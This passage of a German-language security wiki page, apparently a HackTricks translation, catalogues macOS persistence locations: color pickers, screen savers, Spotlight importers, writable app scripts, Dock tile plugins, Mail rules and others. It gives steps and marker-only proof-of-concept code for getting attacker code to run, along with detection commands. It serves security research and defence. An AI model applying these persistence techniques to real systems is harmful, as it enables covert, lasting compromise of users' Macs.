- **Auslöser:** Der Benutzer fügt die Eingabequelle unter **Systemeinstellungen → Tastatur → Texteingabe** hinzu bzw. aktiviert sie und wählt oder verwendet sie anschließend. Ein Bundle, das lediglich in das Verzeichnis kopiert wurde, ist kein Beleg dafür, dass macOS es startet. [Apples aktueller Leitfaden zu Eingabequellen](https://support.apple.com/guide/mac-help/mchl84525d76/mac) beschreibt das Aktivieren von und Wechseln zwischen Quellen; [Apples InputMethodKit-Dokumentation](https://developer.apple.com/documentation/inputmethodkit) behandelt Eingabemethoden mit ausführbarem Code.
- **Ausführungskontext und Voraussetzungen:** Die Methode wird im Kontext des angemeldeten Benutzers ausgeführt, vorbehaltlich der Registrierung der Eingabemethode, der Codesignierung und der aktuellen Sicherheitsprüfungen von macOS. Bei bereits aktivierten Methoden mit einer beschreibbaren ausführbaren Datei müssen Pfad und Signatur gesondert geprüft werden.

Apples [älterer Hinweis zu Eingabemethoden von Drittanbietern](https://developer.apple.com/library/archive/qa/qa1810/_index.html) warnte bereits davor, dass bestimmte Palette-Eingabemethoden durch bloßes Kopieren in diese Verzeichnisse nicht einmal unter „Eingabequellen“ angezeigt werden. Auf dem für die Untersuchung verwendeten Mac mit macOS 26.5.2 existiert das Benutzerverzeichnis, aber es war kein Bundle installiert oder aktiviert. Daher handelt es sich um einen dokumentierten, an Bedingungen geknüpften Pfad und nicht um ein lokales Laufzeitergebnis.

### <span class="translation-source-anchor" id="farbwähler"></span><span class="translation-source-anchor" id="color-pickers"></span>Farbauswahlwerkzeuge

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Nützlich, um eine Sandbox zu umgehen: [🟠](https://emojipedia.org/large-orange-circle)
  - Eine ganz bestimmte Aktion muss stattfinden
  - Sie landen in einer anderen Sandbox
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Speicherort

- `/Library/ColorPickers`
  - Root-Rechte erforderlich
  - Auslöser: Das Farbauswahlwerkzeug verwenden
- `~/Library/ColorPickers`
  - Auslöser: Das Farbauswahlwerkzeug verwenden

#### <span class="translation-source-anchor" id="description--exploit"></span>Beschreibung und Exploit

**Kompilieren Sie ein Farbauswahlwerkzeug** als Bundle mit Ihrem Code (Sie könnten beispielsweise [**dieses hier**](https://github.com/viktorstrate/color-picker-plus)] verwenden), fügen Sie einen Konstruktor hinzu (wie im [Abschnitt über Bildschirmschoner](macos-auto-start-locations.md#screen-saver)) und kopieren Sie das Bundle nach `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Wenn das Farbauswahlwerkzeug anschließend aufgerufen wird, sollte auch Ihr Bundle ausgeführt werden.

Dies setzt voraus, dass eine kompatible App das Farbauswahlfenster des Systems öffnet und das installierte Farbauswahlwerkzeug auswählt. [Apples Leitfaden zum Farbauswahlfenster](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) beschreibt die Speicherorte für die älteren Bundles. Bei einer lokalen Prüfung der Pfade wurde der ältere XPC-Dienst für Farbauswahlwerkzeuge gefunden, auf dem für die Untersuchung verwendeten Mac war jedoch kein Farbauswahlwerkzeug installiert oder geladen; schließen Sie aus dem Pfad allein nicht auf eine TCC-Umgehung.

Beachten Sie, dass die Binärdatei, die Ihre Bibliothek lädt, einer **sehr restriktiven Sandbox** unterliegt: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### Finder-Sync-Plugins

**Ausarbeitung**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Ausarbeitung**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: **Nein, da du deine eigene App ausführen musst**
- TCC-Umgehung: Hängt von der Sandbox und den Berechtigungen der aktivierten Erweiterung ab; eine allgemeine Umgehungsmöglichkeit ist nicht bekannt.

#### <span class="translation-source-anchor" id="location-17"></span>Speicherort

- Eine bestimmte App

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Beschreibung und Exploit

Ein Anwendungsbeispiel mit einer Finder-Sync-Erweiterung [**findest du hier**](https://github.com/D00MFist/InSync).

Anwendungen können `Finder Sync Extensions` haben. Diese Erweiterung befindet sich innerhalb einer Anwendung, die ausgeführt wird. Damit die Erweiterung ihren Code ausführen kann, **muss sie außerdem** mit einem gültigen Apple-Entwicklerzertifikat signiert sein, in einer **Sandbox ausgeführt werden** (wobei Ausnahmen mit weniger strengen Einschränkungen hinzugefügt werden können) und etwa wie folgt registriert werden:<sup>[[21]](#references)[[22]](#references)</sup>

Eine installierte Erweiterung muss außerdem **aktiviert** sein und für einen relevanten Finder-Speicherort oder ein relevantes Element aufgerufen werden; ein beliebiges `.appex`-Bundle zu schreiben, reicht nicht aus. [Apples Finder-Sync-API](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) macht den Aktivierungsstatus zugänglich. Die folgenden `pluginkit`-Befehle veranschaulichen die explizite Registrierung und Aktivierung, keinen automatischen Start allein durch das Ablegen einer Datei. Dieser Weg wurde anhand der Dokumentation geprüft; auf dem für die Untersuchung verwendeten Mac wurde keine neue Erweiterung installiert oder aktiviert.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Bildschirmschoner

Artikel: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Artikel: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [🟠](https://emojipedia.org/large-orange-circle)
  - Du landest jedoch in einer gewöhnlichen Anwendungssandbox
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Speicherort

- `/System/Library/Screen Savers`
  - Root-Rechte erforderlich
  - **Auslöser**: Den Bildschirmschoner auswählen
- `/Library/Screen Savers`
  - Root-Rechte erforderlich
  - **Auslöser**: Den Bildschirmschoner auswählen
- `~/Library/Screen Savers`
  - **Auslöser**: Den Bildschirmschoner auswählen

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Beschreibung & Exploit

Erstelle ein neues Projekt in Xcode und wähle die Vorlage zum Erstellen eines neuen **Bildschirmschoners** aus. Füge dann deinen Code hinzu, zum Beispiel den folgenden Code zum Erzeugen von Logs.<sup>[[23]](#references)[[24]](#references)</sup>

**Erstelle einen Build** davon und kopiere das `.saver`-Bundle nach **`~/Library/Screen Savers`**. Öffne dann die Benutzeroberfläche für Bildschirmschoner. Wenn du einfach darauf klickst, sollten zahlreiche Logs erzeugt werden:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Beachte, dass du in den Entitlements der Binärdatei, die diesen Code lädt (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`), **`com.apple.security.app-sandbox`** findest und dich deshalb **innerhalb der gewöhnlichen Anwendungssandbox** befindest.

Saver-Code:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### Spotlight-Plugins

Ausarbeitung: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Sie landen jedoch in einer Anwendungssandbox.
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)
  - Die Sandbox scheint sehr eingeschränkt zu sein.

#### <span class="translation-source-anchor" id="location-19"></span>Speicherorte

- `~/Library/Spotlight/`
  - **Auslöser**: Eine neue Datei mit einer vom Spotlight-Plugin verwalteten Erweiterung wird erstellt.
- `/Library/Spotlight/`
  - **Auslöser**: Eine neue Datei mit einer vom Spotlight-Plugin verwalteten Erweiterung wird erstellt.
  - Root erforderlich
- `/System/Library/Spotlight/`
  - **Auslöser**: Eine neue Datei mit einer vom Spotlight-Plugin verwalteten Erweiterung wird erstellt.
  - Root erforderlich
- `Some.app/Contents/Library/Spotlight/`
  - **Auslöser**: Eine neue Datei mit einer vom Spotlight-Plugin verwalteten Erweiterung wird erstellt.
  - Neue App erforderlich

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Beschreibung und Ausnutzung

Spotlight ist die integrierte Suchfunktion von macOS. Sie soll Nutzern **schnellen und umfassenden Zugriff auf die Daten auf ihren Computern** ermöglichen.\
Um diese schnelle Suche zu ermöglichen, unterhält Spotlight eine **proprietäre Datenbank** und erstellt einen Index, indem es **die meisten Dateien analysiert**. So lassen sich sowohl Dateinamen als auch Dateiinhalte schnell durchsuchen.<sup>[[25]](#references)</sup>

Der zugrunde liegende Mechanismus von Spotlight umfasst einen zentralen Prozess namens „mds“, was für **„Metadatenserver“ steht.** Dieser Prozess koordiniert den gesamten Spotlight-Dienst. Hinzu kommen mehrere „mdworker“-Daemons, die verschiedene Wartungsaufgaben übernehmen, etwa die Indizierung unterschiedlicher Dateitypen (`ps -ef | grep mdworker`). Diese Aufgaben werden durch Spotlight-Importer-Plugins oder **„.mdimporter-Bundles**“ ermöglicht. Sie versetzen Spotlight in die Lage, Inhalte verschiedenster Dateiformate zu verstehen und zu indizieren.

Die Plugins oder **`.mdimporter`**-Bundles befinden sich an den zuvor genannten Orten. Ein neues Bundle muss erkannt werden und zu einem Dateityp passen; außerdem muss Spotlight tatsächlich eine passende Datei indizieren. Das bloße Kopieren eines Bundles beweist nicht, dass es geladen wurde. [Apples MDImporter-Referenz](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) knüpft das Laden an eine geeignete geänderte Datei. Die Ausführung von Spotlight-Importern unter macOS 26 wurde hier nicht getestet.

Es ist möglich, **alle geladenen `mdimporters` zu finden**, indem man Folgendes ausführt:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

Und beispielsweise wird **/Library/Spotlight/iBooksAuthor.mdimporter** verwendet, um diese Dateitypen zu parsen (unter anderem mit den Erweiterungen `.iba` und `.book`):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Wenn du die Plist anderer `mdimporter` prüfst, findest du den Eintrag **`UTTypeConformsTo`** möglicherweise nicht. Das liegt daran, dass es sich um einen integrierten _Uniform Type Identifier_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) handelt, für den keine Dateiendungen angegeben werden müssen.
>
> Außerdem haben die standardmäßigen System-Plug-ins immer Vorrang. Ein Angreifer kann daher nur auf Dateien zugreifen, die nicht bereits von Apples eigenen `mdimporters` indiziert werden.

Um einen eigenen Importer zu erstellen, können Sie mit diesem Projekt beginnen: [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer). Ändern Sie anschließend den Namen und **`CFBundleDocumentTypes`** und fügen Sie **`UTImportedTypeDeclarations`** hinzu, damit der Importer die gewünschte Dateiendung unterstützt. Tragen Sie diese Änderungen auch in **`schema.xml`** ein.\
**Ändern** Sie dann den Code der Funktion **`GetMetadataForFile`** so, dass Ihre Payload ausgeführt wird, wenn eine Datei mit der verarbeiteten Dateiendung erstellt wird.

**Baue und kopiere deinen neuen `.mdimporter`** schließlich an einen der drei zuvor genannten Orte. Ob er geladen wurde, kannst du prüfen, indem du **die Logs überwachst** oder **`mdimport -L`** ausführst.

> [!TIP]
> Obwohl die Sandbox des Importers sehr restriktiv ist, indiziert `mdworker` Dateien mit **privilegiertem Lesezugriff**. Ein bösartiger `.mdimporter` kann daher den *Inhalt* von Dateien an TCC-geschützten Orten (Downloads, Bilder, Schreibtisch, …) lesen und gesammelte Metadaten ohne TCC-Abfrage exfiltrieren — der **„Sploitlight“-TCC-Bypass (CVE-2025-31199)**, der in macOS Sequoia 15.4 behoben wurde.<sup>[[55]](#references)</sup>

Die eigenständige macOS-26-Technik, bei der geschützte Bytes statt über System-Logs über **Darwin-Benachrichtigungsnamen** übertragen werden, wird unter [Datenabfluss durch Spotlight-Importer über Darwin-Benachrichtigungsnamen](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names) beschrieben.<sup>[[57]](#references)</sup>

### <span class="translation-source-anchor" id="preference-pane"></span>~~Einstellungsbereich~~

> [!CAUTION]
> Es sieht so aus, als würde das nicht mehr funktionieren.

Bericht: [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Erfordert eine bestimmte Aktion des Benutzers
- TCC-Bypass: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-20"></span>Speicherort

- **`/System/Library/PreferencePanes`**
- **`/Library/PreferencePanes`**
- **`~/Library/PreferencePanes`**

#### <span class="translation-source-anchor" id="description-5"></span>Beschreibung

Es sieht so aus, als würde das nicht mehr funktionieren.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="application-script-files"></span>Skriptdateien von Anwendungen

Bericht: [https://theevilbit.github.io/beyond/beyond_0010/](https://theevilbit.github.io/beyond/beyond_0010/)<sup>[[37]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Die Zielanwendung muss jedoch installiert sein und vom Opfer gestartet oder verwendet werden
- TCC-Bypass: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-21"></span>Speicherort

Ein **interpretiertes Skript, das eine installierte Anwendung oder ein installiertes Tool tatsächlich ausführt** und das der Akteur verändern kann. Prüfe die Berechtigungen der Datei und den Aufrufpfad; allein eine `.sh`- oder `.py`-Datei zu finden, reicht nicht aus. Laut Apples [Leitfaden zur Codesignierung](https://developer.apple.com/library/archive/documentation/Security/Conceptual/CodeSigningGuide/Procedures/Procedures.html) sind die Ressourcen signierter App-Bundles, einschließlich Skripten, durch die Signatur geschützt. Wird ein Skript innerhalb des Bundles bearbeitet, ist dieser Schutz nicht mehr intakt; die Änderung kann bei der Validierung des Bundles erkannt oder blockiert werden. Bei einem externen Skript wie dem Launcher von Homebrew gelten andere Bedingungen für Signierung und Vertrauenswürdigkeit. Zu den historischen Beispielen aus dem Bericht gehören:

- **`/Applications/Sublime Text.app/Contents/MacOS/sublime.py`** – ein Skript, das von älteren Versionen von Sublime Text verwendet wurde; für die installierte Version müssen die Datei und ihre Verwendung beim Start überprüft werden. Auf dem Test-Mac war es nicht vorhanden.
- **`/opt/homebrew/bin/brew`** (Apple Silicon) oder **`/usr/local/bin/brew`** (Intel) – ein Bash-Launcher, der ausgeführt wird, wenn dieser `brew`-Pfad aufgerufen wird, sofern er installiert ist und der Akteur Schreibzugriff darauf hat. `/opt/homebrew/bin/brew` war auf dem Test-Mac ein beschreibbares Bash-Skript; das ist eine lokale Beobachtung, keine allgemeine Regel für Homebrew-Berechtigungen.
- **`idlemain.py` von IDLE** innerhalb eines Python-App-Bundles – zum Schreiben sind möglicherweise Administratorrechte erforderlich, ausgeführt wird es jedoch mit der Identität des IDLE-Benutzers.
- **`/Library/Application Support/Wireshark/ChmodBPF/ChmodBPF`** – ein Shell-Skript, das früher mit Root-Rechten ausgeführt wurde, wenn der zugehörige `org.wireshark.ChmodBPF`-launchd-Job installiert war. Auf dem Test-Mac waren weder das Skript noch der Job vorhanden.

#### <span class="translation-source-anchor" id="description--exploitation-13"></span>Beschreibung und Ausnutzung

Manche Tools und Apps führen zur Laufzeit interpretierte Skripte aus. Ein beschreibbares Skript kann hinzugefügte Befehle ausführen, wenn es das nächste Mal von seinem jeweiligen Aufrufer gestartet wird, sofern Signaturvalidierung, Quarantäne und andere Prüfungen dies zulassen. Die ursprüngliche Untersuchung demonstrierte dies anhand mehrerer Installationen aus dem Jahr 2019; überprüfe deren Pfade und Auslöser für die jeweilige Zielversion erneut.<sup>[[37]](#references)</sup>

```python
# Marker-only injection test on a COPY of Homebrew's launcher. The relocated
# copy may fail its normal Homebrew logic; the marker checks script execution.
import pathlib, subprocess, tempfile

source = pathlib.Path('/opt/homebrew/bin/brew')
with tempfile.TemporaryDirectory(prefix='ht-script-copy-') as root:
    target = pathlib.Path(root) / 'brew'
    marker = pathlib.Path(root) / 'ran'
    lines = source.read_text().splitlines(keepends=True)
    target.write_text(lines[0] + '/usr/bin/touch ' + str(marker) + '\n' + ''.join(lines[1:]))
    target.chmod(0o700)
    subprocess.run([str(target), '--version'], capture_output=True, timeout=15)
    print('marker fired:', marker.exists())
```

Dieser Kopiertest erzeugte `marker fired: True` unter macOS 26.5.2; der ursprüngliche Launcher blieb unverändert. Er belegt, dass der Einfügepunkt in der Kopie ausgeführt wird, nicht aber, dass ein verändertes signiertes App-Bundle oder eine echte Homebrew-Installation sämtliche Startprüfungen bestehen würde.

### Dock-Tile-Plugins

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0032/](https://theevilbit.github.io/beyond/beyond_0032/)<sup>[[38]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Erfordert eine App, die das Plug-in deklariert, damit es vom Dock entdeckt/registriert und verarbeitet wird
  - Das Plugin wird in einen **von Apple signierten** Helper geladen, der keine App-Sandbox-Entitlement hat und bei dem die **Library Validation deaktiviert** ist. Dieser Helper wurde in der zitierten Untersuchung nicht in der Benutzeroberfläche von Background Task Management angezeigt; seine Sichtbarkeit auf einer Zielversion sollte überprüft werden.
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-22"></span>Speicherort

- **`<App>.app/Contents/PlugIns/<name>.docktileplugin`**, referenziert über den Schlüssel **`NSDockTilePlugIn`** in der `Info.plist` der App; die eigene `Info.plist` des Plugins setzt **`NSPrincipalClass`**.

#### <span class="translation-source-anchor" id="beschreibung--exploitation-3"></span><span class="translation-source-anchor" id="description--exploitation-14"></span>Beschreibung und Ausnutzung

Wenn eine App `NSDockTilePlugIn` deklariert, kann das Dock das referenzierte Bundle beim Anmelden oder beim Hinzufügen ihrer Kachel in den XPC-Helper **`com.apple.dock.external.extra`** laden (`...extra.arm64` auf Apple Silicon); die App selbst muss dafür nicht gestartet werden. Dafür muss die App von macOS entdeckt/registriert und akzeptiert werden. Der Helper ist **von Apple signiert**, hat keine `com.apple.security.app-sandbox`-Entitlement und hat `com.apple.security.cs.disable-library-validation`. Die Methode **`setDockTile:`** der Hauptklasse wird beim Laden aufgerufen; von dort aus kann sie Distributed Notifications (z. B. `com.apple.screenIsLocked`) für spätere Ereignisse abonnieren.<sup>[[38]](#references)</sup>

Unter macOS 26.5.2 bestätigte eine rein lesende Untersuchung von `codesign` die Apple-Signatur und die Entitlements des Helpers; außerdem deklarierten mehrere installierte Apps `NSDockTilePlugIn`. Auf diesem Mac wurde kein neues Plug-in installiert oder geladen; die Ausführung eines neu erstellten Bundles unter dieser Version bleibt daher ungetestet.

```bash
# Enumerate apps already shipping a Dock tile plugin (hijack / template targets)
for a in /Applications/*.app /System/Applications/*.app; do
  v=$(/usr/libexec/PlistBuddy -c 'Print :NSDockTilePlugIn' "$a/Contents/Info.plist" 2>/dev/null) \
    && echo "$a -> $v"
done
# e.g. on macOS 26: Calendar.app, App Store.app, System Settings.app, plus 3rd-party Warp.app / ChatGPT.app
```

```objc
// Principal class, built as MyPlugin.docktileplugin, placed in <App>.app/Contents/PlugIns/
// App Info.plist:    NSDockTilePlugIn = MyPlugin.docktileplugin
// Plugin Info.plist: NSPrincipalClass = MyDockPlugin , CFBundlePackageType = BNDL
@interface MyDockPlugin : NSObject <NSDockTilePlugIn>
@end
@implementation MyDockPlugin
- (void)setDockTile:(NSDockTile *)dockTile {
    system("touch /tmp/hacktricks_docktile");   // runs when the tile is added to the Dock / at login
}
@end
```

### <span class="translation-source-anchor" id="widgets-notification-center--widgetkit"></span>Widgets (Mitteilungszentrale / WidgetKit)

Ausführlicher Bericht: [https://theevilbit.github.io/beyond/beyond_0033/](https://theevilbit.github.io/beyond/beyond_0033/)<sup>[[39]](#references)</sup>

- Nützlich zum Umgehen der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Die Widget-Erweiterung läuft in einem **eigenen Prozess**, und ihr Hinzufügen löst **keine** Warnung der Background Task Management aus
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)
  - Die Konfigurations-Plist liegt in einem TCC-geschützten Container. Um sie von außerhalb zu bearbeiten, sind daher Full Disk Access oder eine TCC-Umgehung erforderlich

#### <span class="translation-source-anchor" id="location-23"></span>Speicherort

- Bundle der Widget-Erweiterung: **`<App>.app/Contents/PlugIns/<Widget>.appex`**
- Aktive/registrierte Widgets: **`~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist`** (Schlüssel `widgets.instances` und `widgets.widgets`)

#### <span class="translation-source-anchor" id="description--exploitation-15"></span>Beschreibung & Ausnutzung

Eine in einer App enthaltene WidgetKit-Erweiterung läuft in **einem eigenen Prozess**, der von der Mitteilungszentrale verwaltet wird. Wenn eine Instanz in `widgets.instances` registriert wird (einem mit base64 `NSKeyedArchiver`-kodierten `CHSWidget`-Blob mit eingebetteten `INIntent`-Daten) und NotificationCenter neu gestartet wird, wird das Widget geladen und sein `TimelineProvider`-/Intent-Code ausgeführt.<sup>[[39]](#references)</sup>

```bash
# Inspect currently-registered widgets (file present on stock macOS)
plutil -p ~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist \
  | grep -iE "widgets?\." | head
```

### <span class="translation-source-anchor" id="mailapp-rules-run-applescript"></span>Mail.app-Regeln (AppleScript ausführen)

Artikel: [https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)<sup>[[42]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mail.app muss jedoch mit einem Account eingerichtet sein und laufen; ausgelöst wird die Regel durch eine eingehende E-Mail
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)
  - Zum Bearbeiten der Regeln/Skripte außerhalb von Mail muss Mail unter modernen macOS-Versionen möglicherweise geschlossen sein und Full Disk Access gewährt werden

#### <span class="translation-source-anchor" id="location-24"></span>Speicherort

- **`~/Library/Mail/V10/MailData/SyncedRules.plist`** (lokale Regeln; `V10` unter Sonoma/Sequoia, `V11`+ unter neueren Versionen)
- **`~/Library/Mobile Documents/com~apple~mail/Data/V10/MailData/ubiquitous_SyncedRules.plist`** (über iCloud synchronisierte Regeln, haben Vorrang)
- Aktivierung der Regeln: **`RulesActiveState.plist`**; AppleScript-Payload: **`~/Library/Application Scripts/com.apple.mail/*.scpt`**

#### <span class="translation-source-anchor" id="description--exploitation-16"></span>Beschreibung und Ausnutzung

Eine **Regel** in Apple Mail kann die Aktion *„Run AppleScript“* enthalten. Wenn ein Angreifer eine Regel hinzufügt, die auf eine präparierte **Betreffzeile** reagiert und ein Angreiferskript ausführt, kann er bei jedem Eintreffen der entsprechenden E-Mail **aus der Ferne auslösbar und unbemerkt** Code im Kontext von Mail ausführen — ein Weg, den viele Persistenz-Scanner übersehen, weil weder ein LaunchAgent noch ein Login Item erstellt wird.<sup>[[42]](#references)</sup> Wenn die Regel die auslösende E-Mail außerdem **löscht**, verbirgt das die Beweise. Verteidiger können direkt danach suchen:<sup>[[43]](#references)</sup>

```bash
# Enumerate Mail rules that invoke AppleScript
grep -A1 -i "AppleScript" ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null
plutil -p ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null | grep -iE "AppleScript|ShouldTransfer|Delete"
```

### <span class="translation-source-anchor" id="configuration-profiles-mobileconfig"></span>Konfigurationsprofile (.mobileconfig)

Ausführliche Darstellung: [https://www.jamf.com/blog/malicious-profiles-come/](https://www.jamf.com/blog/malicious-profiles-come/)<sup>[[44]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🔴](https://emojipedia.org/large-red-circle)
  - Modernes macOS erfordert eine **manuelle Genehmigung durch den Benutzer** in den Systemeinstellungen → *Geräteverwaltung* (eine stille Installation über `profiles install` ist außerhalb von MDM nicht mehr möglich)
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-25"></span>Speicherort

- Installierte Profile liegen unter **`/Library/Managed Preferences/`** und **`/var/db/ConfigurationProfiles/`**; ein Profil ist eine XML-Plist mit einem `PayloadContent`-Array.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-10"></span><span class="translation-source-anchor" id="description--exploitation-17"></span>Beschreibung und Ausnutzung

Ein `.mobileconfig` ermöglicht keine direkte Codeausführung, kann aber Konfigurationen wie eine **vertrauenswürdige Root-CA** (`com.apple.security.root`), einen **globalen oder PAC-Proxy** (`com.apple.proxy.*`), **verwaltete Einstellungen** (`com.apple.ManagedClient.preferences`) oder Einschränkungen dauerhaft hinterlegen. Unter macOS 10.15 und neuer besagt Apples [`PayloadRemovalDisallowed` Definition](https://developer.apple.com/documentation/devicemanagement/toplevel), dass das Setzen auf `true` bei einem **manuell installierten** Profil ohne Payload für ein Entfernungspasswort zum Entfernen eine **Administratorauthentifizierung** erfordert; dadurch wird das Profil nicht grundsätzlich unabnehmbar. Für über MDM installierte Profile gelten separate Regeln für Verwaltung und Entfernung.<sup>[[44]](#references)</sup>

> [!WARNING]
> Ein einfaches Konfigurationsprofil hat **keinen Payload-Typ, der beliebige `LaunchDaemon`/`LaunchAgent`-Dateien ablegt**. Um auf diese Weise einen Daemon zu installieren, sind eine vollständige **MDM-Registrierung** sowie ein Verwaltungsagent oder Skript erforderlich — betrachte `.mobileconfig` nicht als Mechanismus zur Bereitstellung über launchd.

```bash
# Inspect installed profiles (user context)
profiles list            # per-user
sudo profiles show       # system (root)
```

### <span class="translation-source-anchor" id="dyld_insert_libraries-persistence"></span>Persistenz mit DYLD_INSERT_LIBRARIES

- Nützlich zur Umgehung der Sandbox: [🔴](https://emojipedia.org/large-red-circle)
